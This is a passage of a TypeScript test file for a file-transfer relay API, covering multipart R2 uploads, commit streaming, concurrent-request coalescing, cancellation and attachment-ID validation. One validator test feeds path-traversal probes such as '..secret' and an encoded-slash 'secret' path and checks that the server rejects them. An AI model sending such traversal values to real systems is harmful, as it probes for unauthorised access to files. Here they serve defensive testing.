      for (const badBody of [{ partNumbers: [] }, { partNumbers: [0] }, { partNumbers: [3] }, { partNumbers: [1, 1] }]) {
        expect((await app.request(`/api/server/srv-1/r2-relay/uploads/${s1Body.id}/parts?sessionName=deck_project_brain`, {
          method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify(badBody),
        })).status).toBe(400);
      }
      const partsRes = await app.request(`/api/server/srv-1/r2-relay/uploads/${s1Body.id}/parts?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ partNumbers: [1, 2] }),
      });
      expect(partsRes.status).toBe(200);
      const partsJson = await partsRes.json() as { parts: Array<{ partNumber: number; url: string; contentLength: number }> };
      expect(partsJson.parts).toHaveLength(2);
      expect(partsJson.parts[0]).toMatchObject({ partNumber: 1, contentLength: part1Size });
      expect(partsJson.parts[1]).toMatchObject({ partNumber: 2, contentLength: part2Size });

      // 4) Resume reuses existing multipart ticket and skips already-uploaded part 1
      const stageResume = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'big.zip', size: largeSize, clientUploadId: 'cid-mp-1', multipart: true, resumeUploadId: s1Body.id }),
      });
      expect(stageResume.status).toBe(200);
      expect(await stageResume.json()).toEqual({
        id: s1Body.id,
        mode: 'multipart',
        partSize: part1Size,
        totalParts: 2,
        uploadedParts: [1],
        resumed: true,
      });

      // 5) Commit with missing part 2 returns 409 incomplete without touching daemon
      const incompleteCommit = await app.request(`/api/server/srv-1/r2-relay/uploads/${s1Body.id}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test', Accept: 'application/x-ndjson' },
      });
      expect(incompleteCommit.status).toBe(409);
      expect(await incompleteCommit.json()).toEqual({ error: 'r2_relay_incomplete', missingParts: [2] });
      expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

      // 6) Streaming NDJSON commit completes via R2 ListParts ETags and emits progress -> done
      sendFileTransferRequestMock.mockImplementationOnce(async (_id, _cmd, _timeout, onProgress) => {
        onProgress?.({ type: 'file.upload_progress', loaded: 4_000_000, total: largeSize });
        return {
          type: FILE_TRANSFER_MSG.UPLOAD_DONE,
          attachment: {
            id: 'att-mp-1', source: 'upload', serverId: '', daemonPath: '/uploads/big.zip',
            originalName: 'big.zip', size: largeSize, createdAt: new Date().toISOString(), downloadable: true,
          },
        };
      });
      const streamCommit = await app.request(`/api/server/srv-1/r2-relay/uploads/${s1Body.id}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test', Accept: 'application/x-ndjson' },
      });
      expect(streamCommit.status).toBe(200);
      expect(streamCommit.headers.get('content-type')).toContain('application/x-ndjson');
      const frames = (await streamCommit.text()).trim().split('\n').map((l) => JSON.parse(l) as Record<string, unknown>);
      expect(frames[0]).toMatchObject({ phase: R2_RELAY_PHASE.PREPARING, loadedBytes: 0, totalBytes: largeSize });
      expect(frames.some((f) => f.phase === R2_RELAY_PHASE.PREPARING && f.loadedBytes === 4_000_000)).toBe(true);
      expect(frames.at(-1)).toMatchObject({
        phase: R2_RELAY_PHASE.DONE,
        ok: true,
        attachment: { id: 'att-mp-1', serverId: 'srv-1' },
      });

      // 7) Idempotent repeat commit returns cached attachment without a second daemon pull
      const repeatCommit = await app.request(`/api/server/srv-1/r2-relay/uploads/${s1Body.id}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      expect(repeatCommit.status).toBe(200);
      expect(await repeatCommit.json()).toMatchObject({ ok: true, attachment: { id: 'att-mp-1' } });
      expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1);

      // 8) Explicit DELETE aborts incomplete multipart upload (with cross-session 403 check)
      fetchMock
        .mockResolvedValueOnce(new Response('<InitiateMultipartUploadResult><UploadId>s3-mp-del</UploadId></InitiateMultipartUploadResult>'))
        .mockResolvedValueOnce(new Response(null, { status: 204 }));
      const stageDel = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST', headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'cancel.zip', size: largeSize, clientUploadId: 'cid-mp-del', multipart: true }),
      });
      const { id: delId } = await stageDel.json() as { id: string };
      expect((await app.request(`/api/server/srv-1/r2-relay/uploads/${delId}?sessionName=deck_other_brain`, {
        method: 'DELETE', headers: { Authorization: 'Bearer test' },
      })).status).toBe(403);
      const delRes = await app.request(`/api/server/srv-1/r2-relay/uploads/${delId}?sessionName=deck_project_brain`, {
        method: 'DELETE', headers: { Authorization: 'Bearer test' },
      });
      expect(delRes.status).toBe(200);
      expect(fetchMock.mock.calls.at(-1)![1]).toMatchObject({ method: 'DELETE' });
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('coalesces concurrent multipart stage/commit, recovers lost Complete responses via HEAD, and disables proxy buffering during streaming heartbeat', async () => {
    const app = makeApp('http://localhost', true);
    const largeSize = R2_RELAY_LIMITS.MULTIPART_THRESHOLD_BYTES + 256;
    const part1Size = R2_RELAY_LIMITS.MULTIPART_PART_SIZE_BYTES;
    const part2Size = 256;

    // 1) Coalesced concurrent stage: single CreateMultipartUpload even under concurrent identical callers
    let resolveCreate!: (res: Response) => void;
    let createCalls = 0;
    const fetchMock = vi.fn((input: string, init?: RequestInit) => {
      const url = new URL(input);
      if (init?.method === 'POST' && url.searchParams.has('uploads')) {
        createCalls += 1;
        return new Promise<Response>((resolve) => { resolveCreate = resolve; });
      }
      if (init?.method === 'GET' && url.searchParams.has('uploadId')) {
        return Promise.resolve(new Response(
          `<ListPartsResult><IsTruncated>false</IsTruncated><Part><PartNumber>1</PartNumber><ETag>"e1"</ETag><Size>${part1Size}</Size></Part><Part><PartNumber>2</PartNumber><ETag>"e2"</ETag><Size>${part2Size}</Size></Part></ListPartsResult>`,
        ));
      }
      return Promise.resolve(new Response(null, { status: 204 }));
    });
    vi.stubGlobal('fetch', fetchMock);
    try {
      const stageReq = () => app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'race.zip', size: largeSize, clientUploadId: 'cid-race-1', multipart: true }),
      });
      const p1 = stageReq();
      const p2 = stageReq();
      await vi.waitFor(() => expect(createCalls).toBe(1));
      resolveCreate(new Response('<InitiateMultipartUploadResult><UploadId>s3-coal-1</UploadId></InitiateMultipartUploadResult>'));
      const [r1, r2] = await Promise.all([p1, p2]);
      expect(r1.status).toBe(200);
      expect(r2.status).toBe(200);
      const b1 = await r1.json() as { id: string };
      const b2 = await r2.json() as { id: string };
      expect(b1.id).toBe(b2.id);
      expect(createCalls).toBe(1);

      // 2) Lost Complete response + retried Complete 404 recovers via HEAD without recreating upload
      let stagePhase: 'complete_dropped' | 'lost_404' = 'complete_dropped';
      let completeCalls = 0;
      fetchMock.mockImplementation((input: string, init?: RequestInit) => {
        const url = new URL(input);
        if (init?.method === 'GET' && url.searchParams.has('uploadId')) {
          if (stagePhase === 'lost_404') return Promise.resolve(new Response('NoSuchUpload', { status: 404 }));
          return Promise.resolve(new Response(
            `<ListPartsResult><IsTruncated>false</IsTruncated><Part><PartNumber>1</PartNumber><ETag>"e1"</ETag><Size>${part1Size}</Size></Part><Part><PartNumber>2</PartNumber><ETag>"e2"</ETag><Size>${part2Size}</Size></Part></ListPartsResult>`,
          ));
        }
        if (init?.method === 'POST' && url.searchParams.has('uploadId')) {
          completeCalls += 1;
          if (stagePhase === 'lost_404') return Promise.resolve(new Response('NoSuchUpload', { status: 404 }));
          stagePhase = 'lost_404';
          return Promise.reject(new TypeError('socket hang up'));
        }
        if (init?.method === 'HEAD') {
          return Promise.resolve(stagedObjectHead(init, largeSize));
        }
        return Promise.resolve(new Response(null, { status: 204 }));
      });
      // After the lost response the same upload is already complete; HEAD confirms the object exists.
      sendFileTransferRequestMock.mockResolvedValueOnce({
        type: FILE_TRANSFER_MSG.UPLOAD_DONE,
        attachment: { id: 'att-head-rec', source: 'upload', serverId: '', daemonPath: '/uploads/race.zip', originalName: 'race.zip', size: largeSize, createdAt: new Date().toISOString(), downloadable: true },
      });
      const recCommit = await app.request(`/api/server/srv-1/r2-relay/uploads/${b1.id}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      expect(recCommit.status).toBe(200);
      expect(completeCalls).toBe(2);

      // Re-staging same upload after R2 completion sees completed: true via HEAD (never deletes ticket)
      const stageCompleted = await stageReq();
      expect(stageCompleted.status).toBe(200);
      expect(await stageCompleted.json()).toMatchObject({ id: b1.id, resumed: true, completed: true });

      // 3) Concurrent commits join single Complete + single daemon pull, AND NDJSON emits immediate frame + heartbeat while pending
      fetchMock.mockImplementation((input: string, init?: RequestInit) => {
        const url = new URL(input);
        if (init?.method === 'POST' && url.searchParams.has('uploads')) {
          return Promise.resolve(new Response('<InitiateMultipartUploadResult><UploadId>s3-hb-1</UploadId></InitiateMultipartUploadResult>'));
        }
        if (init?.method === 'GET' && url.searchParams.has('uploadId')) {
          return Promise.resolve(new Response(
            `<ListPartsResult><IsTruncated>false</IsTruncated><Part><PartNumber>1</PartNumber><ETag>"e1"</ETag><Size>${part1Size}</Size></Part><Part><PartNumber>2</PartNumber><ETag>"e2"</ETag><Size>${part2Size}</Size></Part></ListPartsResult>`,
          ));
        }
        if (init?.method === 'POST' && url.searchParams.has('uploadId')) {
          completeCalls += 1;
          return new Promise<Response>(() => {});
        }
        return Promise.resolve(new Response(null, { status: 204 }));
      });
      completeCalls = 0;
      sendFileTransferRequestMock.mockReset();

      const stageHb = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'hb.zip', size: largeSize, clientUploadId: 'cid-hb-1', multipart: true }),
      });
      const { id: hbId } = await stageHb.json() as { id: string };

      let resolveComplete!: (res: Response) => void;
      fetchMock.mockImplementation((input: string, init?: RequestInit) => {
        const url = new URL(input);
        if (init?.method === 'GET' && url.searchParams.has('uploadId')) {
          return Promise.resolve(new Response(
            `<ListPartsResult><IsTruncated>false</IsTruncated><Part><PartNumber>1</PartNumber><ETag>"e1"</ETag><Size>${part1Size}</Size></Part><Part><PartNumber>2</PartNumber><ETag>"e2"</ETag><Size>${part2Size}</Size></Part></ListPartsResult>`,
          ));
        }
        if (init?.method === 'POST' && url.searchParams.has('uploadId')) {
          completeCalls += 1;
          return new Promise<Response>((resolve) => { resolveComplete = resolve; });
        }
        return Promise.resolve(new Response(null, { status: 204 }));
      });

      vi.useFakeTimers();
      try {
        const streamRes = await app.request(`/api/server/srv-1/r2-relay/uploads/${hbId}/commit?sessionName=deck_project_brain`, {
          method: 'POST', headers: { Authorization: 'Bearer test', Accept: 'application/x-ndjson' },
        });
        expect(streamRes.status).toBe(200);
        expect(streamRes.headers.get('x-accel-buffering')).toBe('no');
        expect(streamRes.headers.get('cache-control')).toContain('no-transform');

        // Frame #1 arrives immediately while CompleteMultipartUpload is STILL pending!
        const reader = streamRes.body!.getReader();
        const decoder = new TextDecoder();
        const firstRead = await reader.read();
        const frame1 = JSON.parse(decoder.decode(firstRead.value).trim());
        expect(frame1).toMatchObject({ phase: R2_RELAY_PHASE.PREPARING, loadedBytes: 0, totalBytes: largeSize });

        // Concurrent commit joins same in-flight Complete without issuing a second CompleteMultipartUpload
        const joinCommit = app.request(`/api/server/srv-1/r2-relay/uploads/${hbId}/commit?sessionName=deck_project_brain`, {
          method: 'POST', headers: { Authorization: 'Bearer test' },
        });
        await vi.waitFor(() => expect(completeCalls).toBe(1));

        // Silent heartbeat arrives during pending Complete/daemon pull BEFORE settling
        await vi.advanceTimersByTimeAsync(R2_RELAY_LIMITS.COMMIT_HEARTBEAT_MS + 50);
        const secondRead = await reader.read();
        const frame2 = JSON.parse(decoder.decode(secondRead.value).trim());
        expect(frame2).toMatchObject({ phase: R2_RELAY_PHASE.PREPARING, loadedBytes: 0 });

        let resolveDaemon!: (v: unknown) => void;
        sendFileTransferRequestMock.mockImplementationOnce(() => new Promise((r) => { resolveDaemon = r; }));
        resolveComplete(new Response('<CompleteMultipartUploadResult><ETag>"final"</ETag></CompleteMultipartUploadResult>'));
        await vi.waitFor(() => expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1));
        resolveDaemon({
          type: FILE_TRANSFER_MSG.UPLOAD_DONE,
          attachment: { id: 'att-hb', source: 'upload', serverId: '', daemonPath: '/uploads/hb.zip', originalName: 'hb.zip', size: largeSize, createdAt: new Date().toISOString(), downloadable: true },
        });

        const restText = decoder.decode((await reader.read()).value);
        expect(JSON.parse(restText.trim())).toMatchObject({ phase: R2_RELAY_PHASE.DONE, ok: true, attachment: { id: 'att-hb' } });
        const joinedJson = await (await joinCommit).json() as { ok: boolean; attachment: { id: string } };
        expect(joinedJson).toMatchObject({ ok: true, attachment: { id: 'att-hb' } });
        expect(completeCalls).toBe(1);
        expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1);
      } finally {
        vi.useRealTimers();
      }
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('supports daemon-offline cancel, pre-stage/in-flight-commit cancel coordination, and scales daemon staging GET TTL for 1–2 GiB uploads', async () => {
    const app = makeApp('http://localhost', true);
    const size1GiB = 1024 * 1024 * 1024;
    const partSize = R2_RELAY_LIMITS.MULTIPART_PART_SIZE_BYTES;
    const partsXml = (total: number) => {
      const items: string[] = [];
      for (let p = 1; p <= total; p++) {
        const len = p < total ? partSize : (size1GiB % partSize || partSize);
        items.push(`<Part><PartNumber>${p}</PartNumber><ETag>"e${p}"</ETag><Size>${len}</Size></Part>`);
      }
      return `<ListPartsResult><IsTruncated>false</IsTruncated>${items.join('')}</ListPartsResult>`;
    };

    // 1) Daemon offline DELETE aborts R2 multipart upload without 503
    let abortCount = 0;
    let resolvePendingComplete!: (r: Response) => void;
    let deletedKeys = 0;
    const fetchMock = vi.fn((input: string, init?: RequestInit) => {
      const url = new URL(input);
      if (init?.method === 'POST' && url.searchParams.has('uploads')) {
        return Promise.resolve(new Response('<InitiateMultipartUploadResult><UploadId>s3-cancel-race</UploadId></InitiateMultipartUploadResult>'));
      }
      if (init?.method === 'GET' && url.searchParams.has('uploadId')) {
        return Promise.resolve(new Response(partsXml(Math.ceil(size1GiB / partSize))));
      }
      if (init?.method === 'POST' && url.searchParams.has('uploadId')) {
        return new Promise<Response>((resolve) => { resolvePendingComplete = resolve; });
      }
      if (init?.method === 'DELETE' && url.searchParams.has('uploadId')) {
        abortCount += 1;
        return Promise.resolve(new Response(null, { status: 204 }));
      }
      if (init?.method === 'DELETE') {
        deletedKeys += 1;
        return Promise.resolve(new Response(null, { status: 204 }));
      }
      return Promise.resolve(new Response(null, { status: 204 }));
    });
    vi.stubGlobal('fetch', fetchMock);
    try {
      const stOffline = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST', headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'offline.zip', size: size1GiB, clientUploadId: 'cid-offline-del', multipart: true }),
      });
      const { id: offId } = await stOffline.json() as { id: string };
      isDaemonConnectedMock.mockReturnValue(false);
      const offlineDel = await app.request(`/api/server/srv-1/r2-relay/uploads/${offId}?sessionName=deck_project_brain`, {
        method: 'DELETE', headers: { Authorization: 'Bearer test' },
      });
      expect(offlineDel.status).toBe(200);
      expect(abortCount).toBe(1);

      // 2) Cancel during pending Complete blocks any daemon pull and cleans completed R2 object
      isDaemonConnectedMock.mockReturnValue(true);
      sendFileTransferRequestMock.mockReset();
      const stRace = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST', headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'commit-cancel.zip', size: size1GiB, clientUploadId: 'cid-commit-cancel', multipart: true }),
      });
      const { id: raceId } = await stRace.json() as { id: string };
      const pendingCommit = app.request(`/api/server/srv-1/r2-relay/uploads/${raceId}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      await vi.waitFor(() => expect(resolvePendingComplete).toBeTypeOf('function'));
      const cancelDuringCommit = app.request(`/api/server/srv-1/r2-relay/uploads/${raceId}?sessionName=deck_project_brain`, {
        method: 'DELETE', headers: { Authorization: 'Bearer test' },
      });
      resolvePendingComplete(new Response('<CompleteMultipartUploadResult><ETag>"done"</ETag></CompleteMultipartUploadResult>'));
      expect((await cancelDuringCommit).status).toBe(200);
      expect((await pendingCommit).status).toBe(409);
      expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
      expect(deletedKeys).toBe(1);

      // 3) Pre-stage cancel by clientUploadId aborts in-flight CreateMultipartUpload
      let resolvePreCreate!: (r: Response) => void;
      fetchMock.mockImplementation((input: string, init?: RequestInit) => {
        const url = new URL(input);
        if (init?.method === 'POST' && url.searchParams.has('uploads')) {
          return new Promise<Response>((resolve) => { resolvePreCreate = resolve; });
        }
        if (init?.method === 'DELETE' && url.searchParams.has('uploadId')) {
          abortCount += 1;
          return Promise.resolve(new Response(null, { status: 204 }));
        }
        return Promise.resolve(new Response(null, { status: 204 }));
      });
      const preStageReq = app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST', headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'pre.zip', size: size1GiB, clientUploadId: 'cid-pre-cancel', multipart: true }),
      });
      await vi.waitFor(() => expect(resolvePreCreate).toBeTypeOf('function'));
      const preDel = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain&clientUploadId=cid-pre-cancel', {
        method: 'DELETE', headers: { Authorization: 'Bearer test' },
      });
      expect(preDel.status).toBe(200);
      resolvePreCreate(new Response('<InitiateMultipartUploadResult><UploadId>s3-pre-abort</UploadId></InitiateMultipartUploadResult>'));
      expect((await preStageReq).status).toBe(409);
      expect(abortCount).toBe(2);

      // 4) Large 1 GiB commit mints staging GET URL TTL covering daemon timeout budget (> 900s)
      fetchMock.mockImplementation((input: string, init?: RequestInit) => {
        const url = new URL(input);
        if (init?.method === 'POST' && url.searchParams.has('uploads')) {
          return Promise.resolve(new Response('<InitiateMultipartUploadResult><UploadId>s3-1g</UploadId></InitiateMultipartUploadResult>'));
        }
        if (init?.method === 'GET' && url.searchParams.has('uploadId')) {
          return Promise.resolve(new Response(partsXml(Math.ceil(size1GiB / partSize))));
        }
        if (init?.method === 'POST' && url.searchParams.has('uploadId')) {
          return Promise.resolve(new Response('<CompleteMultipartUploadResult><ETag>"1g"</ETag></CompleteMultipartUploadResult>'));
        }
        return Promise.resolve(new Response(null, { status: 204 }));
      });
      sendFileTransferRequestMock.mockResolvedValueOnce({
        type: FILE_TRANSFER_MSG.UPLOAD_DONE,
        attachment: { id: 'att-1g', source: 'upload', serverId: '', daemonPath: '/uploads/1g.zip', originalName: '1g.zip', size: size1GiB, createdAt: new Date().toISOString(), downloadable: true },
      });
      const st1g = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST', headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: '1g.zip', size: size1GiB, clientUploadId: 'cid-1gib-test', multipart: true }),
      });
      expect(st1g.status).toBe(200);
      const { id: id1g } = await st1g.json() as { id: string };
      expect((await app.request(`/api/server/srv-1/r2-relay/uploads/${id1g}/commit?sessionName=deck_project_brain`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      })).status).toBe(200);
      const uploadFetchCmd = sendFileTransferRequestMock.mock.calls[0]![1] as { downloadUrl: string };
      const expiresSec = Number(new URL(uploadFetchCmd.downloadUrl).searchParams.get('X-Amz-Expires'));
      expect(expiresSec).toBeGreaterThan(R2_RELAY_LIMITS.URL_TTL_SECONDS);
      expect(expiresSec).toBeGreaterThanOrEqual(Math.ceil(fileTransferUploadTimeoutMs(size1GiB) / 1000));
      expect(expiresSec).toBeLessThanOrEqual(R2_RELAY_LIMITS.OBJECT_TTL_MS / 1000);

      // 5) Owner HTTP disconnect during shared CreateMultipartUpload preserves ticket & R2 session for live joined waiter
      let resolveSharedCreate: ((r: Response) => void) | undefined;
      let sharedAbortCalls = 0;
      let sharedCreateCalls = 0;
      fetchMock.mockImplementation((input: string, init?: RequestInit) => {
        const url = new URL(input);
        if (init?.method === 'POST' && url.searchParams.has('uploads')) {
          sharedCreateCalls += 1;
          return new Promise<Response>((resolve) => { resolveSharedCreate = resolve; });
        }
        if (init?.method === 'DELETE' && url.searchParams.has('uploadId')) {
          sharedAbortCalls += 1;
          return Promise.resolve(new Response(null, { status: 204 }));
        }
        return Promise.resolve(new Response(null, { status: 204 }));
      });

      const ownerController = new AbortController();
      const ownerStageReq = app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        signal: ownerController.signal,
        body: JSON.stringify({ filename: 'shared-waiter.zip', size: size1GiB, clientUploadId: 'cid-shared-waiter', multipart: true }),
      });
      await vi.waitFor(() => expect(resolveSharedCreate).toBeTypeOf('function'));

      const beforeJoinQueryCount = queryOneMock.mock.calls.length;
      const joinedWaiterReq = app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ filename: 'shared-waiter.zip', size: size1GiB, clientUploadId: 'cid-shared-waiter', multipart: true }),
      });
      // Wait until the joined waiter has cleared auth + body parsing and incremented inFlight.waiters
      await vi.waitFor(() => expect(queryOneMock.mock.calls.length).toBeGreaterThan(beforeJoinQueryCount));
      await new Promise((r) => setTimeout(r, 10));

      // Owner HTTP request disconnects while joined waiter remains connected
      ownerController.abort();
      resolveSharedCreate!(new Response('<InitiateMultipartUploadResult><UploadId>s3-shared-live</UploadId></InitiateMultipartUploadResult>'));

      expect((await ownerStageReq).status).toBe(409);
      const joinedWaiterRes = await joinedWaiterReq;
      expect(joinedWaiterRes.status).toBe(200);
      const joinedWaiterBody = await joinedWaiterRes.json() as { id: string };
      expect(sharedCreateCalls).toBe(1);
      expect(sharedAbortCalls).toBe(0);

      // Joined waiter can still request part URLs from the preserved shared ticket
      const partsAfterOwnerDrop = await app.request(`/api/server/srv-1/r2-relay/uploads/${joinedWaiterBody.id}/parts?sessionName=deck_project_brain`, {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
        body: JSON.stringify({ partNumbers: [1] }),
      });
      expect(partsAfterOwnerDrop.status).toBe(200);
      expect(sharedAbortCalls).toBe(0);

      // Explicit DELETE still cleans up the shared session when invoked
      const explicitDel = await app.request(`/api/server/srv-1/r2-relay/uploads/${joinedWaiterBody.id}?sessionName=deck_project_brain`, {
        method: 'DELETE',
        headers: { Authorization: 'Bearer test' },
      });
      expect(explicitDel.status).toBe(200);
      expect(sharedAbortCalls).toBe(1);
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it('accepts Rust edge pth_/upl_/dir_ handles across machine-file-handle, download-token, download, and r2-relay/downloads while rejecting malformed IDs', async () => {
    const app = makeApp('http://localhost', true);
    const controlledOwnerRow = {
      user_id: 'user-1',
      node_role: 'controlled',
      exec_enabled: true,
      revoked_at: null,
      access_role: 'owner',
      access_source: 'owner',
      exec_granted: false,
      status: 'active',
      owner_status: 'active',
    };

    // 1) machine-file-handle returns Rust pth_<24hex> handle -> download-token -> download
    queryOneMock.mockResolvedValue(controlledOwnerRow);
    hasDaemonCapabilityMock.mockReturnValue(true);
    const pthId = 'pth_0123456789abcdef01234567';
    const uplId = 'upl_89abcdef0123456789abcdef';
    const dirId = 'dir_fedcba9876543210fedcba98';
    const legacyHexId = 'aabbccdd11223344aabbccdd11223344.txt';

    sendFileTransferRequestMock.mockImplementation(async (_reqId, rawCmd) => {
      const cmd = rawCmd as Record<string, unknown>;
      if (cmd.type === FILE_TRANSFER_MSG.PATH_HANDLE) {
        return {
          type: FILE_TRANSFER_MSG.PATH_HANDLE_DONE,
          requestId: String(cmd.requestId),
          attachment: {
            id: pthId,
            source: 'local',
            serverId: '',
            daemonPath: '/var/log/edge.log',
            createdAt: new Date().toISOString(),
            downloadable: true,
          },
          sourceIdentity: { size: 5, mtimeMs: 1, device: 2, inode: 3 },
        };
      }
      if (cmd.type === FILE_TRANSFER_MSG.DOWNLOAD_STREAM) {
        throw new Error('stream_fallback_to_inline');
      }
      if (cmd.type === FILE_TRANSFER_MSG.DOWNLOAD) {
        return {
          type: FILE_TRANSFER_MSG.DOWNLOAD_DONE,
          content: Buffer.from(`body:${String(cmd.attachmentId)}`).toString('base64'),
          mime: 'text/plain',
          filename: 'edge.log',
        };
      }
      if (cmd.type === R2_RELAY_MSG.DOWNLOAD) {
        return { type: R2_RELAY_MSG.DONE, filename: `${String(cmd.attachmentId)}.bin`, size: 5, downloadId: cmd.downloadId };
      }
      throw new Error(`Unexpected command: ${String(cmd.type)}`);
    });

    const handleRes = await app.request('/api/server/controlled-1/machine-file-handle', {
      method: 'POST',
      headers: { Authorization: 'Bearer source-token', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: '/var/log/edge.log' }),
    });
    expect(handleRes.status).toBe(200);
    const handleBody = await handleRes.json() as { attachment: { id: string } };
    expect(handleBody.attachment.id).toBe(pthId);

    for (const validId of [pthId, uplId, dirId, `${pthId}.log`, legacyHexId]) {
      const tokRes = await app.request(`/api/server/controlled-1/uploads/${validId}/download-token`, {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
      });
      expect(tokRes.status, validId).toBe(200);
      const { token } = await tokRes.json() as { token: string };

      const dlRes = await app.request(`/api/server/controlled-1/uploads/${validId}/download?token=${token}`);
      expect(dlRes.status, validId).toBe(200);
      expect(await dlRes.text()).toBe(`body:${validId}`);
    }

    // Controlled node keeps keep-fallback semantics on R2 download route (returns 204 even for valid prefixed IDs)
    const controlledR2Res = await app.request(`/api/server/controlled-1/r2-relay/downloads/${pthId}`, {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
    });
    expect(controlledR2Res.status).toBe(204);

    // 2) r2-relay/downloads accepts pth_, upl_, dir_ (and .ext) on an R2-capable full node and forwards exact attachmentId
    queryOneMock.mockResolvedValue({
      user_id: 'user-1', node_role: 'full', exec_enabled: true, revoked_at: null,
      access_role: 'owner', access_source: 'owner', exec_granted: false,
    });
    hasDaemonCapabilityMock.mockReturnValue(true);
    vi.stubGlobal('fetch', vi.fn());
    try {
      for (const validId of [pthId, uplId, dirId, `${uplId}.bin`, legacyHexId]) {
        const r2Res = await app.request(`/api/server/srv-1/r2-relay/downloads/${validId}`, {
          method: 'POST',
          headers: { Authorization: 'Bearer test' },
        });
        expect(r2Res.status, validId).toBe(200);
        const lines = (await r2Res.text()).trim().split('\n').map((l) => JSON.parse(l) as Record<string, unknown>);
        expect(lines.some((e) => e.phase === R2_RELAY_PHASE.READY)).toBe(true);
      }
    } finally {
      vi.unstubAllGlobals();
    }

    // 3) Malformed / unknown-prefix / traversal / missing-hex IDs remain rejected with 400
    sendFileTransferRequestMock.mockClear();
    for (const badId of ['foo_0123456789abcdef', 'pth_', 'upl_', 'dir_', 'PTH_01234567', 'invalid', 'bad!id', 'abc%20123', '..secret', 'pth_0123%2Fsecret']) {
      const tokBad = await app.request(`/api/server/controlled-1/uploads/${badId}/download-token`, {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
      });
      expect(tokBad.status, `download-token ${badId}`).toBe(400);
      await expect(tokBad.json()).resolves.toEqual({ error: 'invalid_attachment_id' });

      const dlBad = await app.request(`/api/server/controlled-1/uploads/${badId}/download`, {
        headers: { Authorization: 'Bearer test' },
      });
      expect(dlBad.status, `download ${badId}`).toBe(400);
      await expect(dlBad.json()).resolves.toEqual({ error: 'invalid_attachment_id' });

      const r2Bad = await app.request(`/api/server/srv-1/r2-relay/downloads/${badId}`, {
        method: 'POST',
        headers: { Authorization: 'Bearer test' },
      });
      expect(r2Bad.status, `r2-relay ${badId}`).toBe(400);
      await expect(r2Bad.json()).resolves.toEqual({ error: R2_RELAY_ERROR.INVALID });
    }
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    // 4) Preserves controlled handle authorization for share participants using pth_... handles
    queryOneMock.mockResolvedValue({
      user_id: 'machine-owner',
      node_role: 'controlled',
      exec_enabled: true,
      revoked_at: null,
      access_role: 'participant',
      access_source: 'share',
      exec_granted: true,
    });
    const ungrantedRes = await app.request(`/api/server/controlled-1/uploads/${uplId}/download`, {
      headers: { Authorization: 'Bearer other-actor' },
    });
    expect(ungrantedRes.status).toBe(403);
    await expect(ungrantedRes.json()).resolves.toEqual({ error: 'forbidden' });
  });
});

describe('FILE_TRANSFER_HTTP_RELAY_ENABLED toggle and bypass guard', () => {
  beforeEach(() => {
    sendFileTransferRequestMock.mockReset();
    isDaemonConnectedMock.mockReset().mockReturnValue(true);
    hasDaemonCapabilityMock.mockReset().mockReturnValue(true);
    daemonConnectionGenerationMock.mockReset().mockReturnValue(1);
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    mockResolveHttpShareAccess.mockReset().mockResolvedValue({ membership: 'none', actor: { kind: 'none' } });
    mockResolveHttpShareAccessForCoveredSession.mockReset();
    queryOneMock.mockReset().mockResolvedValue({
      user_id: 'user-1',
      node_role: 'full',
      exec_enabled: true,
      revoked_at: null,
      access_role: 'owner',
      access_source: 'owner',
      exec_granted: false,
    });
    executeMock.mockClear();
  });

  it('rejects HTTP proxy upload, download-token, and download with 403 before parsing multipart or touching daemon when disabled', async () => {
